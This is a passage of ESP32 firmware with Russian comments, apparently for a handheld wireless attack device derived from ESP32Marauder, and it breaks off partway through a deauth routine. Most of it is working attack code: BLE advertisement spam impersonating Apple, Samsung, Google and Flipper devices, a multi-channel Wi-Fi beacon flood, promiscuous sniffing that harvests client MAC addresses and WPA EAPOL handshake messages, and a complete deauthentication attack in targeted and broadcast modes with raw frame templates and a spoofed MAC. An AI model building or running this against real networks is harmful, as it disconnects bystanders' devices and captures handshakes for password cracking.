  // НЕ перезапускаем его (перезапуск сбрасывает connection-состояние).
  // Реальных пакетов не шлём — счётчик Sent не Increasing, показываем Conn.
  if (bleSpamType != 6) {
    // Пассивный спам: новый payload каждый раз
    NimBLEAdvertisementData advData = getBLEPayload(bleSpamType);
    pBLEAdv->setAdvertisementData(advData);
    pBLEAdv->start();
    bleSpamPacketCount++;
  }

  // Обновляем экран раз в 500 мс
  static uint32_t lastDraw = 0;
  if ((uint32_t)(millis() - lastDraw) >= 500) {
    lastDraw = millis();
    spr.setTextColor(TFT_WHITE, TFT_BLACK);
    char info[32];
    if (bleSpamType == 6) {
      int cnt = __atomic_load_n(&bleConnectCount, __ATOMIC_RELAXED);
      snprintf(info, sizeof info, "Conn: %d", cnt);
    } else {
      snprintf(info, sizeof info, "Sent: %d", bleSpamPacketCount);
    }
    spr.drawString(info, 4, 36, 1);
    spr.pushSprite(0, 0);
  }
}

void openBLEMenu() {
  curScreen = SCR_BLE_MENU;
  static const char* bleItems[] = {"BLE Scan", "BLE Spam"};
  static const char* hint = "OK=sel  BACK";
  drawList("BLE", bleItems, 2, bleMenuIdx, hint, calcScroll(bleMenuIdx, 2, LIST_VISIBLE));
}

void openBLESpamMenu() {
  curScreen = SCR_BLE_SPAM_MENU;
  static const char* spamItems[] = {"Apple", "Samsung", "Google", "Flipper", "BT Names", "All", "GATT Pair"};
  static const char* hint = "OK=start  BACK";
  drawList("BLE Spam Type", spamItems, 7, bleSpamType, hint, calcScroll(bleSpamType, 7, LIST_VISIBLE));
}

void openApMenu() {
  curScreen = SCR_AP_MENU;
  enterSub(AP_ITEMS, 5);
  drawSub();
}

// === Редактирование значений: энкодер меняет, OK подтверждает ===
// Минимальная настройка: канал 1-13, count 5-40 (кратно 5), SSID/pass — цикл пресетов
void editBeaconCount() {
  // Цикл: 5, 10, 15, 20, 25, 30, 35, 40 (кратно 5, min 5, max 40)
  int options[] = {5, 10, 15, 20, 25, 30, 35, 40};
  int optCount = 8;
  // Найти текущий индекс в цикле
  static int optIdx = 1;  // по умолчанию 10
  // Если текущее значение не из списка — сбросить на 10
  bool found = false;
  for (int i = 0; i < optCount; i++) {
    if (options[i] == beaconCount) { optIdx = i; found = true; break; }
  }
  if (!found) optIdx = 1;
  optIdx = (optIdx + 1) % optCount;
  beaconCount = options[optIdx];
  drawSub();
}
// === Интервал между beacon'ами ===
void editBeaconInterval() {
  // Цикл: 1, 5, 10, 50, 100 мс
  int options[] = {1, 5, 10, 50, 100};
  static int optIdx = 1;  // по умолчанию 5 мс
  optIdx = (optIdx + 1) % 5;
  beaconInterval = options[optIdx];
  drawSub();
}

// === TX Power ===
// Цикл: 3 / 5 / 10 / 20 dBm (12/20/40/80 quarter-dBm).
// set_max_tx_power НЕ вызываем здесь: WiFi в меню выключен (ESP_ERR_WIFI_NOT_STARTED).
// Применяется только в startBeaconSpam().
void editBeaconPower() {
  int options[] = {12, 20, 40, 80};
  static int optIdx = 3;   // по умолчанию 80 qdBm = 20 dBm
  optIdx = (optIdx + 1) % 4;
  beaconPower = options[optIdx];
  drawSub();
}

void editApSSID() {
  const char* presets[] = {"MARADER-AP", "MyNetwork", "Lab-Test"};
  static int pIdx = 0;
  pIdx = (pIdx + 1) % 3;
  strlcpy(apSSID, presets[pIdx], sizeof apSSID);
  drawSub();
}
void editApPass() {
  const char* presets[] = {"marader12345", "password123", "12345678"};
  static int pIdx = 0;
  pIdx = (pIdx + 1) % 3;
  strlcpy(apPass, presets[pIdx], sizeof apPass);
  drawSub();
}

// === Показать IP ESP32 (экран живёт до BACK/OK — без блокирующего delay) ===
void showApIP() {
  curScreen = SCR_APINFO;
  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString("AP Info", 2, 2, 1);
  spr.setTextColor(TFT_WHITE, TFT_BLACK);

  char line[40];
  if (apRunning) {
    snprintf(line, sizeof line, "Status: RUNNING");
    spr.drawString(line, 4, 20, 1);
    snprintf(line, sizeof line, "SSID: %s", apSSID);
    fitText(line, sizeof line, 150);
    spr.drawString(line, 4, 32, 1);
    snprintf(line, sizeof line, "IP: %s", WiFi.softAPIP().toString().c_str());
    spr.drawString(line, 4, 44, 1);
    snprintf(line, sizeof line, "Clients: %d", WiFi.softAPgetStationNum());
    spr.drawString(line, 4, 56, 1);
  } else {
    snprintf(line, sizeof line, "Status: STOPPED");
    spr.drawString(line, 4, 20, 1);
    spr.drawString("Start AP first", 4, 35, 1);
  }

  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("OK/BACK", 4, HINT_Y, 1);
  spr.pushSprite(0, 0);
}

// === Сгенерировать пароль: показать КАНДИДАТ, сохранить только по OK ===
// Старый apPass не трогается: BACK = честная отмена (подсказка UI совпадает).
void genApPassword() {
  genPassword(passCand, sizeof passCand, 10);
  curScreen = SCR_GENPASS;

  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString("Password Generated", 2, 2, 1);
  spr.setTextColor(TFT_GREEN, TFT_BLACK);
  char line[70];
  snprintf(line, sizeof line, "%s", passCand);
  fitText(line, sizeof line, 156, 2);
  spr.drawString(line, 4, 30, 2);
  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("OK=save BACK=cancel", 4, HINT_Y, 1);
  spr.pushSprite(0, 0);
}

// ============================ BEACON SPAM ============================
// Реальная реализация: сырой 802.11 beacon кадр через esp_wifi_80211_tx.
// VERIFIED: esp_wifi_80211_tx есть в esp_wifi.h core 2.0.17 (line 1021).
// Приём из ESP32Marauder: hidden AP + esp_wifi_80211_tx(WIFI_IF_AP).
// STA без ассоциации TX-путь может быть неактивен — beacon'ы «в никуда».
// Останавливается long-press кнопки (антидребезг BTN_DEBOUNCE_MS,
// удержание BTN_LONG_PRESS_MS).

void startBeaconSpam() {
  curScreen = SCR_BEACON_RUN;
  wifiSelected = 0;

  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString(L("Beacon Spam","Spam Beacon"), 2, 2, 1);
  spr.setTextColor(TFT_WHITE, TFT_BLACK);
  char ssidLine[40];
  snprintf(ssidLine, sizeof ssidLine, "SSID: %s", beaconSSID);
  spr.drawString(ssidLine, 4, 24, 1);
  char st[24];
  snprintf(st, sizeof st, "Status: starting...");
  spr.drawString(st, 4, 44, 1);
  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("HOLD=stop", 4, HINT_Y, 1);
  spr.pushSprite(0, 0);

  // --- WiFi: hidden AP (STA не шлёт beacon без ассоциации) ---
  // Конфиг скрытой AP. ssid_hidden=1 → beacon_interval можно поставить большой,
  // т.к. мы сами шлём beacon'ы вручную.
  stopSniffing();  // чистое состояние (promiscuous off)
  wifi_config_t ap_cfg = {};
  ap_cfg.ap.ssid_hidden     = 1;
  ap_cfg.ap.beacon_interval = 10000;
  ap_cfg.ap.ssid_len        = 0;

  esp_wifi_stop();
  esp_wifi_set_storage(WIFI_STORAGE_RAM);
  esp_wifi_set_mode(WIFI_MODE_AP);
  esp_wifi_set_config(WIFI_IF_AP, &ap_cfg);
  esp_wifi_start();
  delay(50);   // дать драйверу подняться

  // TX power в quarter-dBm (beaconPower уже в qdBm, кламп до 80 = 20 dBm)
  esp_wifi_set_max_tx_power((int8_t)constrain(beaconPower, 0, TX_POWER_MAX_QDBM));

  int targets = (beaconCount >= BEACON_MIN && beaconCount <= BEACON_MAX) ? beaconCount : BEACON_MAX;
  int sent = 0;

  // Список SSID: [0] = фиксированный beaconSSID, остальные — случайные.
  // Если beaconSSID пустой — только случайные.
  String ssidList[40];   // максимум BEACON_MAX
  int uniqueCount = 0;

  if (beaconSSID[0] != '\0') {
    ssidList[uniqueCount++] = String(beaconSSID);
  }

  for (int i = 0; i < targets && uniqueCount < BEACON_MAX; i++) {
    String newSSID;
    int attempts = 0;
    do {
      newSSID = generateRandomSSID();
      attempts++;
      bool dup = false;
      for (int j = 0; j < uniqueCount; j++) {
        if (ssidList[j] == newSSID) { dup = true; break; }
      }
      if (!dup) break;
    } while (attempts < 10);
    if (uniqueCount < BEACON_MAX) ssidList[uniqueCount++] = newSSID;
  }
  targets = uniqueCount;   // обновляем: реальное количество SSID

  // --- Спам по каналам, неблокирующий опрос кнопки ---
  uint32_t spamStart = millis();
  bool     running    = true;
  bool     btnWasDown = false;
  uint32_t btnPressAt = 0;
  static uint32_t lastDraw = 0;

  while (running) {
    // ---------- проход по всем 13 каналам ----------
    for (int ch = 1; ch <= 13 && running; ch++) {
      // Переключаем канал. delay(2) — минимальная пауза для PLL.
      esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
      delay(2);

      // 3 повтора каждого SSID на канале — клиенты успевают увидеть.
      for (int rep = 0; rep < 3 && running; rep++) {
        for (int i = 0; i < targets && running; i++) {
          char ssid[33];
          ssidList[i].toCharArray(ssid, 33);
          if (sendBeacon(ssid, ch)) sent++;
          delay(beaconInterval);
        }
      }

      // ---------- опрос кнопки с фронтом (антидребезг 30 мс) ----------
      bool raw = digitalRead(ENC_SW);
      if (raw == LOW && !btnWasDown) {
        btnWasDown = true;
        btnPressAt = millis();
      } else if (raw == HIGH) {
        btnWasDown = false;
      }
      if (btnWasDown && (uint32_t)(millis() - btnPressAt) >= BTN_LONG_PRESS_MS) {
        running = false;
        break;
      }
    }

    // ---------- обновление экрана раз в 500 мс (статический таймер) ----------
    if ((uint32_t)(millis() - lastDraw) >= 500) {
      lastDraw = millis();
      spr.setTextColor(TFT_GREEN, TFT_BLACK);
      char prog[32];
      snprintf(prog, sizeof prog, "Sent: %d (%lus)", sent, (millis() - spamStart) / 1000UL);
      spr.drawString(prog, 4, 56, 1);
      spr.pushSprite(0, 0);
    }

    // ---------- таймаут-страховка 60 с ----------
    if ((uint32_t)(millis() - spamStart) > 60000UL) break;
  }

  // ---------- финальный экран «Done» ----------
  spr.setTextColor(TFT_GREEN, TFT_BLACK);
  char done[32];
  snprintf(done, sizeof done, "Done: %d sent", sent);
  spr.drawString(done, 4, 56, 1);
  spr.pushSprite(0, 0);
  delay(800);

  // ---------- WiFi OFF + возврат в меню ----------
  esp_wifi_stop();
  esp_wifi_set_mode(WIFI_MODE_STA);
  esp_wifi_start();
  curScreen = SCR_BEACON_MENU;
  drawSub();
}

// Минимальный валидный beacon frame (128 bytes типовой)
// Frame Control:0x80, Dur:0, BSSID, Seq/Intel, SSID, DS params, EAN, RSN IE (упрощённо)
bool sendBeacon(const char* ssid, uint8_t channel) {
  uint8_t frame[256] = {0};
  int idx = 0;

  // === MAC header (24 bytes) ===
  // Frame Control: Type=0 (Management), Subtype=8 (Beacon), Flags=0
  frame[idx++] = 0x80;  // Protocol version + Type
  frame[idx++] = 0x00;  // Flags

  // Duration: 0x0000 (для beacon в infrastructure mode)
  frame[idx++] = 0x00; frame[idx++] = 0x00;

  // Addr1 (Destination): BROADCAST ff:ff:ff:ff:ff:ff
  uint8_t broadcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
  memcpy(&frame[idx], broadcast, 6); idx += 6;

  // Addr2 (BSSID / Source): рандомный локальный адрес
  uint8_t bssid[6];
  bssid[0] = 0x02;  // locally administered, unicast
  bssid[1] = random(256);
  bssid[2] = random(256);
  bssid[3] = random(256);
  bssid[4] = random(256);
  bssid[5] = random(256);
  memcpy(&frame[idx], bssid, 6); idx += 6;

  // Addr3 (BSSID): тот же что Addr2
  memcpy(&frame[idx], bssid, 6); idx += 6;

  // Sequence Control: fragment=0, sequence=0 (driver перезапишет если en_sys_seq=true)
  frame[idx++] = 0x00; frame[idx++] = 0x00;

  // === Beacon body (fixed part, 12 bytes) ===
  // Timestamp (8 bytes): текущее время (или 0)
  uint32_t ts = micros();
  frame[idx++] = ts & 0xFF;
  frame[idx++] = (ts >> 8) & 0xFF;
  frame[idx++] = (ts >> 16) & 0xFF;
  frame[idx++] = (ts >> 24) & 0xFF;
  frame[idx++] = 0x00; frame[idx++] = 0x00; frame[idx++] = 0x00; frame[idx++] = 0x00;

  // Beacon Interval: 0x0064 (100 TU = ~102.4 ms)
  frame[idx++] = 0x64; frame[idx++] = 0x00;

  // Capability Information: ESS + Short Preamble
  // bit 0: ESS=1, bit 1: Short Preamble=1 -> 0x0011 (little endian: 0x11 0x00)
  frame[idx++] = 0x11; frame[idx++] = 0x00;

  // === Information Elements ===

  // SSID Parameter Set (IE id=0)
  int ssidLen = strlen(ssid);
  if (ssidLen > 32) ssidLen = 32;
  frame[idx++] = 0x00;  // IE id: SSID
  frame[idx++] = ssidLen;
  memcpy(&frame[idx], ssid, ssidLen); idx += ssidLen;

  // DS Parameter Set (IE id=3): текущий канал
  frame[idx++] = 0x03;
  frame[idx++] = 0x01;
  frame[idx++] = channel;

  // === Отправка ===
  // en_sys_seq=true: драйвер сам проставит sequence number (требование после WiFi start)
  // Приём из ESP32Marauder: WIFI_IF_AP (STA без ассоциации TX может быть неактивен)
  esp_err_t err = esp_wifi_80211_tx(WIFI_IF_AP, frame, idx, true);

  return err == ESP_OK;
}

// ============================ CREATE AP ============================
void startCreateAP() {
  curScreen = SCR_AP_RUN;

  // Валидация: SSID 1..32 без управляющих символов
  size_t ssidLen = strlen(apSSID);
  bool ssidOk = (ssidLen >= 1 && ssidLen <= 32);
  for (size_t i = 0; i < ssidLen && ssidOk; i++) {
    if ((unsigned char)apSSID[i] < 0x20 || (unsigned char)apSSID[i] == 0x7F) ssidOk = false;
  }
  // Пароль: 0 (открытая) или 8..63 (WPA2). 1..7 — невалидный WPA2-PSK.
  size_t passLen = strlen(apPass);
  if (passLen > 0 && (passLen < 8 || passLen > 63)) {
    char line[48];
    snprintf(line, sizeof line, "PASS 1-7? use 8-63");
    spr.fillSprite(TFT_BLACK);
    spr.setTextColor(TFT_CYAN, TFT_BLACK);
    spr.drawString("Create AP", 2, 2, 1);
    spr.setTextColor(TFT_RED, TFT_BLACK);
    spr.drawString("Bad password", 4, 24, 1);
    spr.setTextColor(TFT_WHITE, TFT_BLACK);
    spr.drawString(line, 4, 40, 1);
    spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
    spr.drawString("BACK", 4, HINT_Y, 1);
    spr.pushSprite(0, 0);
    return;
  }

  char line[40];
  snprintf(line, sizeof line, "SSID: %s", apSSID);   // без String-аллокации
  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString("Create AP", 2, 2, 1);
  spr.setTextColor(TFT_WHITE, TFT_BLACK);
  spr.drawString(line, 4, 24, 1);
  spr.pushSprite(0, 0);

  // Канал: дефолтный softAP-овский (1) — UI канал не настраивает (правило
  // владельца «AP без канала»); max_connection=3: лимит клиентов.
  bool ok;
  if (passLen >= 8) {
    ok = WiFi.softAP(apSSID, apPass, 1, 0, 3);   // channel 1 = дефолт WiFi.h
  } else {
    ok = WiFi.softAP(apSSID, nullptr, 1, 0, 3);
  }
  apRunning = ok;   // ДО отрисовки: экран и флаг согласованы сразу

  spr.setTextColor(ok ? TFT_GREEN : TFT_RED, TFT_BLACK);
  spr.drawString(ok ? "AP RUNNING" : "AP FAILED", 4, 46, 1);
  if (ok) {
    spr.setTextColor(TFT_WHITE, TFT_BLACK);
    spr.drawString(WiFi.softAPIP().toString().c_str(), 4, 58, 1);
    if (passLen < 8) {
      spr.setTextColor(TFT_YELLOW, TFT_BLACK);
      spr.drawString("OPEN NETWORK!", 4, 34, 1);   // пароль игнорируется — честно
    }
  } else {
    logErr(-1, "softAP");
  }
  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("BACK=stop", 4, HINT_Y, 1);
  spr.pushSprite(0, 0);
}

// ============================ DEAUTH ============================
// Принцип: сканируем сети → выбираем точку → sniffing (promiscuous mode)
// собирает MAC-адреса станций, шлющих трафик через эту AP → выбираем
// устройство → шлём directed deauth (AP→client) на канал точки каждые 50 мс.
// Останавливается long-press BACK.

// --- Promiscuous sniffing: собираем Adjacency/Data кадры от станций ---
// MAC-адреса из Addr2 (source) кадров, приходящих на канал целевой AP.
// Формат wifi_promiscuous_pkt_t: rx_ctrl (36 байт) + payload[0].
static void snifferCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_DATA && type != WIFI_PKT_MGMT) return;
  wifi_promiscuous_pkt_t* pkt = (wifi_promiscuous_pkt_t*)buf;
  uint8_t* frame = pkt->payload;
  if (pkt->rx_ctrl.sig_len < 24) return;  // короткий кадр — не 802.11 data/mgmt

  // === ACTIVE EAPOL: классификация handshake ДО станционных фильтров ===
  // Фильтры ниже выбрасывают кадры от AP (msg1/msg3), поэтому EAPOL-учёт
  // живёт своим независимым блоком, пока идёт deauth-сессия EAPOL-режима.
  if (eapolActiveDeauth && type == WIFI_PKT_DATA && pkt->rx_ctrl.sig_len >= 40) {
    uint8_t* p = frame;
    if (memcmp(&p[16], eapolTargetBssid, 6) == 0) {
      int off = -1;
      if (p[30] == 0x88 && p[31] == 0x8e) off = 32;
      else if (p[32] == 0x88 && p[33] == 0x8e) off = 34;
      if (off >= 0) {
        eapolCount++;
        eapolLast = millis();
        int ki = off + 5;
        if (ki + 1 < pkt->rx_ctrl.sig_len) {
          uint16_t key_info = (p[ki] << 8) | p[ki + 1];
          bool ack = key_info & (1 << 7);
          bool mic = key_info & (1 << 8);
          bool sec = key_info & (1 << 9);
          uint8_t bit = 0xFF;
          if (ack && !mic && !sec) bit = 0;
          else if (!ack && mic && !sec) bit = 1;
          else if (ack && mic && sec) bit = 2;
          else if (!ack && mic && sec) bit = 3;
          if (bit < 4) eapolMsgMask |= (1 << bit);
        }
      }
    }
  }

  uint8_t fc0 = frame[0];
  uint8_t ftype = fc0 & 0x0C;            // биты 2-3: 0=mgmt, 0x08=ctrl, 0x0C=data
  uint8_t subtype = (fc0 >> 4) & 0x0F;
  uint8_t fromDs  = (fc0 >> 2) & 0x01;   // бит FromDS

  uint8_t* addr2 = &frame[10];  // SA / TA (MAC станции)
  uint8_t* addr3 = &frame[16];  // BSSID (для data STA→AP и mgmt)

  // === ФИЛЬТР 1: только кадры от целевого BSSID ===
  // Для data STA→AP: Addr3 = BSSID (равен AP), Addr2 = MAC станции.
  // Для assoc req: Addr3 = BSSID, Addr2 = MAC станции.
  // Значит addr3 == deauthTargetBssid — сильный признак «наш клиент».
  if (memcmp(addr3, deauthTargetBssid, 6) != 0) return;

  // === ФИЛЬТР 2: не от самой AP ===
  // Assoc Response / Beacon / Probe Response имеют Addr2 = AP.
  if (memcmp(addr2, deauthTargetBssid, 6) == 0) return;

  // === ФИЛЬТР 3: только ассоциированные / ассоциирующиеся ===
  //   subtype 0 = Association Request        → клиент ассоциируется
  //   subtype 2 = Reassociation Request      → переассоциируется
  //   subtype 4 = Probe Request              → ПРОПУСКАЕМ (не ассоциирован)
  //   subtype 1 = Association Response       → ПРОПУСКАЕМ (идёт от AP)
  //   subtype 3 = Reassociation Response     → ПРОПУСКАЕМ (идёт от AP)
  bool isData = (ftype == 0x0C);
  bool isMgmt = (ftype == 0x00) && (subtype == 0 || subtype == 2);
  if (!isData && !isMgmt) return;

  // === ФИЛЬТР 4: Data от станции ===
  // If FromDS=1 → кадр идёт ОТ AP (адресован клиенту). Source — AP, не клиент.
  if (isData && fromDs) return;

  // === Broadcast/multicast ===
  // MAC multicast (бит0=1) — не конкретный клиент.
  if (addr2[0] & 0x01) return;

  // Дедупликация: добавляем, если ещё нет
  for (int i = 0; i < deauthStationCount; i++) {
    if (memcmp(deauthStations[i].mac, addr2, 6) == 0) return;
  }
  if (deauthStationCount < DEAUTH_MAX_STATIONS) {
    memcpy(deauthStations[deauthStationCount].mac, addr2, 6);
    deauthStations[deauthStationCount].valid = true;
    deauthStationCount++;
  }
}

// Включить promiscuous sniffing на канале целевой AP
void startSniffing(uint8_t channel) {
  stopAP();  // смена радио: гасим AP явно (apRunning=false)
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  applyWifiStorageOnce();
  delay(50);
  esp_wifi_set_protocol(WIFI_IF_STA, WIFI_PROTOCOL_11B | WIFI_PROTOCOL_11G | WIFI_PROTOCOL_11N);
  wifi_promiscuous_filter_t filter = { .filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA };
  esp_wifi_set_promiscuous_filter(&filter);
  esp_wifi_set_promiscuous_rx_cb(&snifferCb);
  esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
  esp_wifi_set_promiscuous(true);
  snifferEnabled = true;
}

void stopSniffing() {
  if (!snifferEnabled) return;
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(NULL);
  snifferEnabled = false;
}

// Отправка одного deauth кадра: directed (AP→station)
// Frame Control: Type=0 (Management), Subtype=10 (0xA0 => 0xC0 в первом байте)
// На основе эталонного кода ESP32Marauder: triplet burst, en_sys_seq=false, reason=2
static const uint8_t DEAUTH_TPL[] = {
  0xC0, 0x00,             // FC: mgmt + deauth
  0x3A, 0x01,             // Duration: 0x013a (NAV, как в Marauder)
  0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,  // Addr1: DA (перепишем)
  0x00,0x00,0x00,0x00,0x00,0x00,  // Addr2: SA/BSS (перепишем)
  0x00,0x00,0x00,0x00,0x00,0x00,  // Addr3: BSSID (перепишем)
  0xF0, 0xFF,             // Sequence: 0xFFF0 (стартовая, драйвер не трогает при en_sys_seq=false)
  0x02, 0x00              // Reason code: 2 = "Previous Authentication no longer valid" (эталон Marauder)
};

void sendDeauthPacket(const uint8_t* targetMac, const uint8_t* apBssid, uint8_t channel) {
  // === PORT ИЗ ESP32MARAUDER (WiFiScan.cpp:10004) ===
  // Marauder использует WIFI_IF_AP, не WIFI_IF_STA!
  // Отправляет 6 пакетов: 3 AP→STA + 3 STA→AP
  // en_sys_seq=false — свой sequence (в AP-режиме работает)
  // КАНАЛ УЖЕ ВЫСТАВЛЕН в startDeauthOnStation / startDeauthBroadcast —
  // повторный set_channel + delay(1) на каждый пакет = простой на ровном месте.

  uint8_t frame[26];
  memcpy(frame, DEAUTH_TPL, sizeof frame);

  // === Пакет 1-3: AP→STA (deauth от точки к клиенту) ===
  frame[4] = targetMac[0]; frame[5] = targetMac[1]; frame[6] = targetMac[2];
  frame[7] = targetMac[3]; frame[8] = targetMac[4]; frame[9] = targetMac[5];
  frame[10] = apBssid[0]; frame[11] = apBssid[1]; frame[12] = apBssid[2];
  frame[13] = apBssid[3]; frame[14] = apBssid[4]; frame[15] = apBssid[5];
  frame[16] = apBssid[0]; frame[17] = apBssid[1]; frame[18] = apBssid[2];
  frame[19] = apBssid[3]; frame[20] = apBssid[4]; frame[21] = apBssid[5];

  for (int i = 0; i < 3; i++) {
    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_AP, frame, sizeof(frame), false);
    if (err == ESP_OK) {
      deauthPacketCount++;
      deauthLastErr = 0;
    } else {
      deauthLastErr = (int)err;
    }
  }

  // === Пакет 4-6: STA→AP (deauth от клиента к точке) ===
  frame[4] = apBssid[0]; frame[5] = apBssid[1]; frame[6] = apBssid[2];
  frame[7] = apBssid[3]; frame[8] = apBssid[4]; frame[9] = apBssid[5];
  frame[10] = targetMac[0]; frame[11] = targetMac[1]; frame[12] = targetMac[2];
  frame[13] = targetMac[3]; frame[14] = targetMac[4]; frame[15] = targetMac[5];
  frame[16] = targetMac[0]; frame[17] = targetMac[1]; frame[18] = targetMac[2];
  frame[19] = targetMac[3]; frame[20] = targetMac[4]; frame[21] = targetMac[5];

  for (int i = 0; i < 3; i++) {
    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_AP, frame, sizeof(frame), false);
    if (err == ESP_OK) {
      deauthPacketCount++;
      deauthLastErr = 0;
    } else {
      deauthLastErr = (int)err;
    }
  }
}

// Запуск deauth-сессии на конкретную станцию
int deauthCurrentTarget = -1;   // индекс целевой станции в deauthStations[]
bool deauthBroadcastMode = false; // true = атака на все станции

void startDeauthOnStation(int stationIdx) {
  if (stationIdx < 0 || stationIdx >= deauthStationCount) return;
  if (!deauthStations[stationIdx].valid) return;

  stopSniffing();  // больше не слушаем, передаём
  deauthBroadcastMode = false;

  // === PORT ИЗ ESP32MARAUDER (WiFiScan.cpp:3077-3120) ===
  // 1. esp_wifi_set_storage(WIFI_STORAGE_RAM)
  // 2. esp_wifi_set_mode(WIFI_MODE_AP) — AP режим!
  // 3. esp_wifi_set_config(WIFI_IF_AP, &ap_config) — скрытая AP
  // 4. esp_wifi_start()
  // 5. setMac() — рандомный MAC
  // 6. changeChannel(channel) — на канал цели
  // 7. esp_wifi_set_promiscuous(true)
  // 8. esp_wifi_set_max_tx_power(80) — максимальная мощность (20 dBm)

  esp_wifi_stop();

  // Переинициализируем в AP-режиме
  wifi_config_t ap_config = {};
  ap_config.ap.ssid_hidden = 1;
  ap_config.ap.beacon_interval = 10000;
  ap_config.ap.ssid_len = 0;

  esp_wifi_set_storage(WIFI_STORAGE_RAM);
  esp_wifi_set_mode(WIFI_MODE_AP);
  esp_wifi_set_config(WIFI_IF_AP, &ap_config);
  esp_wifi_start();
  delay(20);

  // Рандомный MAC (как Marauder setMac())
  uint8_t mac[6];
  esp_wifi_get_mac(WIFI_IF_AP, mac);
  mac[0] = (mac[0] & 0xFC) | (esp_random() & 0x03);  // local administered
  mac[1] = esp_random() & 0xFF;
  mac[2] = esp_random() & 0xFF;
  mac[3] = esp_random() & 0xFF;
  mac[4] = esp_random() & 0xFF;
  mac[5] = esp_random() & 0xFF;
  esp_wifi_set_mac(WIFI_IF_AP, mac);

  // Канал цели
  esp_wifi_set_channel(deauthTargetChannel, WIFI_SECOND_CHAN_NONE);
  delay(2);

  // Promiscuous + максимальная мощность
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_max_tx_power(80);  // 20 dBm, как Marauder

  deauthCurrentTarget = stationIdx;
  deauthRunning = true;
  deauthStartTime = millis();
  deauthLastPacket = 0;
  deauthPacketCount = 0;
  deauthLastErr = 0;
  curScreen = SCR_DEAUTH_RUN;

  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString(L("Deauth Running","Deauth Idet"), 2, 2, 1);
  spr.setTextColor(TFT_WHITE, TFT_BLACK);
  spr.drawString("Target:", 4, 20, 1);
  char macStr[20];
  snprintf(macStr, sizeof macStr, "%02X:%02X:%02X:%02X:%02X:%02X",
           deauthStations[stationIdx].mac[0], deauthStations[stationIdx].mac[1],
           deauthStations[stationIdx].mac[2], deauthStations[stationIdx].mac[3],
           deauthStations[stationIdx].mac[4], deauthStations[stationIdx].mac[5]);
  spr.drawString(macStr, 4, 32, 1);
  spr.setTextColor(TFT_GREEN, TFT_BLACK);
  spr.drawString("Sending deauth...", 4, 48, 1);
  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("HOLD=stop", 4, HINT_Y, 1);
  spr.pushSprite(0, 0);

}

// Broadcast deauth: атака на ВСЕ станции сразу
void startDeauthBroadcast() {
  if (deauthStationCount == 0) return;

  stopSniffing();
  deauthBroadcastMode = true;

  // Та же инициализация, что и для directed deauth
  esp_wifi_stop();
  delay(50);

  wifi_config_t ap_config = {};
  ap_config.ap.ssid_hidden = 1;
  ap_config.ap.beacon_interval = 10000;
  ap_config.ap.ssid_len = 0;

  esp_wifi_set_storage(WIFI_STORAGE_RAM);
  esp_wifi_set_mode(WIFI_MODE_AP);
  esp_wifi_set_config(WIFI_IF_AP, &ap_config);
  esp_wifi_start();
  delay(50);

  uint8_t mac[6];
  esp_wifi_get_mac(WIFI_IF_AP, mac);
  mac[0] = (mac[0] & 0xFC) | (esp_random() & 0x03);
  mac[1] = esp_random() & 0xFF;
  mac[2] = esp_random() & 0xFF;
  mac[3] = esp_random() & 0xFF;
  mac[4] = esp_random() & 0xFF;
  mac[5] = esp_random() & 0xFF;
  esp_wifi_set_mac(WIFI_IF_AP, mac);

  esp_wifi_set_channel(deauthTargetChannel, WIFI_SECOND_CHAN_NONE);
  delay(5);

  esp_wifi_set_promiscuous(true);
  esp_wifi_set_max_tx_power(82);

  deauthCurrentTarget = -1;  // broadcast mode
  deauthRunning = true;
  deauthStartTime = millis();
  deauthLastPacket = 0;
  deauthPacketCount = 0;
  deauthLastErr = 0;
  curScreen = SCR_DEAUTH_RUN;

  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_RED, TFT_BLACK);
  spr.drawString(L("BROADCAST DEAUTH","BROADCAST DEAUTH"), 2, 2, 1);
  spr.setTextColor(TFT_WHITE, TFT_BLACK);
  spr.drawString("All stations:", 4, 20, 1);
  char countStr[16];
  snprintf(countStr, sizeof countStr, "%d targets", deauthStationCount);
  spr.drawString(countStr, 4, 32, 1);
  spr.setTextColor(TFT_YELLOW, TFT_BLACK);
  spr.drawString("Flooding deauth...", 4, 48, 1);
  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("HOLD=stop", 4, HINT_Y, 1);
  spr.pushSprite(0, 0);
}

void stopDeauth() {
  if (!deauthRunning) return;
  deauthRunning = false;
  deauthCurrentTarget = -1;

  // Сброс залипшего состояния
  memset(deauthTargetBssid, 0, 6);
  deauthTargetChannel = 0;
  deauthBroadcastMode = false;
  deauthLastErr = 0;
  deauthPacketCount = 0;

  // Возвращаем WiFi в исходное состояние (esp_wifi_stop синхронный — delay не нужен)
  esp_wifi_stop();
  esp_wifi_set_mode(WIFI_MODE_STA);
  esp_wifi_start();
}

// Вызывается из loop() когда curScreen == SCR_DEAUTH_RUN
void tickDeauth() {
  if (!deauthRunning) return;
  // Long press уже обработан в loop() → onBack() → stopDeauth()
